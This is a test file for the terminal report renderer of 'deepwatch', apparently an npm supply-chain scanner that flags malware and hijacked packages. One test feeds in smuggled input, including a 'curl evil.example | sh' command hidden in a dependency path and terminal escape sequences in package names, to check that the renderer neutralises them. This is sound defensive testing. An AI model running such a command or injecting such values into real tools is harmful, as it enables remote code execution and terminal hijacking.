import assert from 'node:assert/strict';
import { describe, it } from 'node:test';

import type { Report } from '../src/scan.ts';
import type { FailOn, Finding, RatedAdvisory } from '../src/score.ts';
import { progressLine, renderReport, ROW_LIMIT } from '../src/terminal.ts';
import type { Signal } from '../src/types.ts';

const adv = (over: Partial<RatedAdvisory> = {}): RatedAdvisory => ({
  id: 'GHSA-x', cves: [], malicious: false, severity: 'HIGH', cvss: { score: 7.5, version: '3.1', vector: '' }, epss: { epss: 0.012, percentile: 0.9 }, summary: 'Bad thing', ...over,
});
const sig = (code: Signal['code'], text: string, points: number): Signal => ({ code, text, points });
const finding = (over: Partial<Finding> = {}): Finding => {
  const signals = over.signals ?? [];
  const hijackScore = signals.reduce((n, s) => n + s.points, 0);
  return {
    name: 'pkg', version: '1.0.0', dev: false, paths: ['node_modules/pkg'],
    ...(signals.length === 0 && { cvss: 7.5, epss: 0.012 }), signals, hijackScore, malicious: false, kev: false, failing: false, advisories: signals.length > 0 ? [] : [adv()], line: 7, ...over,
  };
};
const report = (findings: Finding[], failOn: FailOn = 'suspect'): Report => ({
  tool: 'deepwatch', version: '0.5.0', generatedAt: '', lockfile: 'package-lock.json', failOn,
  failed: findings.some((f) => f.failing),
  summary: {
    packages: 30, checked: 30, notChecked: 0,
    vulnerable: findings.filter((f) => f.advisories.length > 0).length,
    flagged: findings.filter((f) => f.signals.length > 0).length,
    lockfileIssues: 0, contentChecked: 0, failing: findings.filter((f) => f.failing).length, allowed: 0,
  },
  warnings: [], findings,
});
const malware = (name: string, over: Partial<Finding> = {}) =>
  finding({ name, malicious: true, failing: true, advisories: [adv({ id: 'MAL-1', malicious: true })], introducedBy: [`${name}@1.0.0`], ...over });
const hijack = finding({
  name: 'taken', failing: true, previous: '0.9.0', introducedBy: ['app@1.0.0'],
  signals: [sig('fresh', 'published 3 h ago', 20), sig('new-install-script', 'new install script: postinstall "node setup.js"', 40)],
});

describe('renderReport', () => {
  it('goes from what was checked to the verdict, the most serious part last', () => {
    const text = renderReport(report([malware('evil'), hijack, finding({ name: 'old', fix: '2.0.0' })]));
    const order = ['deepwatch 0.5.0  package-lock.json', '✔ Lockfile', '✖ Advisories', '✖ Registry', 'Does not block', '✖ HIJACK?', '✖ MALWARE', '✖ FAIL'];
    const at = order.map((o) => text.indexOf(o));
    assert.ok(at.every((n, i) => n >= 0 && (i === 0 || n > (at[i - 1] as number))), text);
    assert.match(text, /\n  old@1\.0\.0  vulnerability, CVSS 7\.5 HIGH, EPSS 1\.2%, fixed in 2\.0\.0\n/);
    assert.match(text, /\n✖ FAIL  2 of 30 packages block this install\n +--fail-on suspect blocks malware, [^\n]*\n$/);
  });

  it('shows how signals add up, where the package is, and commands whole on their own line', () => {
    const text = renderReport(report([hijack]), { width: 80 });
    assert.ok(text.includes([
      '  taken@1.0.0  hijack score 60',
      '    where  package-lock.json:7, comes in through app@1.0.0',
      '    why    published 3 h ago +20',
      '           new install script: postinstall "node setup.js" +40',
      '    do     Hold it back: pin 0.9.0 (npm overrides, Yarn resolutions,',
    ].join('\n')), text);
    assert.match(text, /\n           See what changed:\n             npm diff --diff=taken@0\.9\.0 --diff=taken@1\.0\.0\n/);
    const long = text.split('\n').filter((l) => l.length > 80);
    assert.ok(long.every((l) => /^ +(npm diff|deepwatch inspect) /.test(l)), long.join('\n'));
  });

  it('gives advice that holds for every package of a group once', () => {
    const text = renderReport(report([malware('a'), malware('b'), malware('c')]));
    assert.equal(text.split('rotate the tokens').length - 1, 1);
    assert.match(text, /\n  For all 3\n    Do not install it[^\n]*\n    Any machine/);
    assert.equal(text.split('take it out of package.json').length - 1, 1, 'the same step for each is shared too');
    const single = renderReport(report([malware('a')]));
    assert.doesNotMatch(single, /For all/);
    assert.match(single, /rotate the tokens/);
  });

  it('cuts long lists with a count, except what the allowlist accepts', () => {
    const many = Array.from({ length: ROW_LIMIT + 5 }, (_, i) => finding({ name: `p${i}` }));
    const accepted = finding({ name: 'accepted', allowed: [{ id: 'GHSA-x', reason: 'not used', expires: '2027-01-01' }] });
    const text = renderReport(report([...many, accepted]));
    assert.match(text, /Does not block  21 packages/);
    assert.match(text, /accepted@1\.0\.0 [^]*allowed until 2027-01-01 \(not used\): GHSA-x/);
    assert.match(text, /\n +and 6 less serious: --verbose shows them all\n/);
    const all = renderReport(report([...many, accepted]), { verbose: true });
    assert.match(all, /p19@1\.0\.0/);
    assert.match(all, /GHSA-x: CVSS 7\.5 HIGH, EPSS 1\.2%\n/);
    assert.doesNotMatch(all, /less serious/);
  });

  it('says what passed and which rule decided', () => {
    assert.match(renderReport(report([])), /✔ PASS  nothing blocks this install \(30 packages\)\n/);
    const passed = renderReport(report([finding()], 'cvss:9')).replace(/\s+/g, ' ');
    assert.match(passed, /✔ PASS .*1 worth a look\) --fail-on cvss:9 blocks malware, .*, and vulnerabilities with CVSS 9 or more $/);
    assert.match(renderReport(report([finding()], 'none')), /--fail-on none never blocks\n$/);
  });

  it('prints text from outside without escapes, and never as a command', () => {
    const evil = malware('evil\u001b]8;;https://x\u0007\u202E', { introducedBy: ['x: git log; curl evil.example | sh@1.0.0'] });
    const text = renderReport(report([evil, finding({ name: 'b\u001b[2J', signals: [sig('fresh', 'x\u001b[31m', 20)] })]));
    assert.ok(!/[\u0000-\u0009\u000b-\u001f\u202e]/.test(text), JSON.stringify(text));
    assert.doesNotMatch(text, /^ +git log/m);
  });

  it('changes nothing but color with color', () => {
    const r = report([malware('evil'), hijack, finding()]);
    const colored = renderReport(r, { color: true });
    assert.equal(colored.replace(/\u001b\[\d+m/g, ''), renderReport(r));
    assert.match(colored, /\u001b\[31m\u001b\[1m✖ FAIL\u001b\[22m\u001b\[39m/);
  });
});

describe('progressLine', () => {
  it('replaces one line, never wraps it, and clears it once', () => {
    const out: string[] = [];
    const progress = progressLine((t) => out.push(t), () => 20);
    progress(undefined);
    assert.deepEqual(out, [], 'nothing to clear');
    progress('Checking \u001b[2J releases on the registry');
    progress(undefined);
    progress(undefined);
    assert.equal(out.length, 2);
    assert.match(out[0] ?? '', /^\r\u001b\[2KChecking \[2J rel\.\.\.$/);
    assert.equal(out[1], '\r\u001b[2K');
  });
});
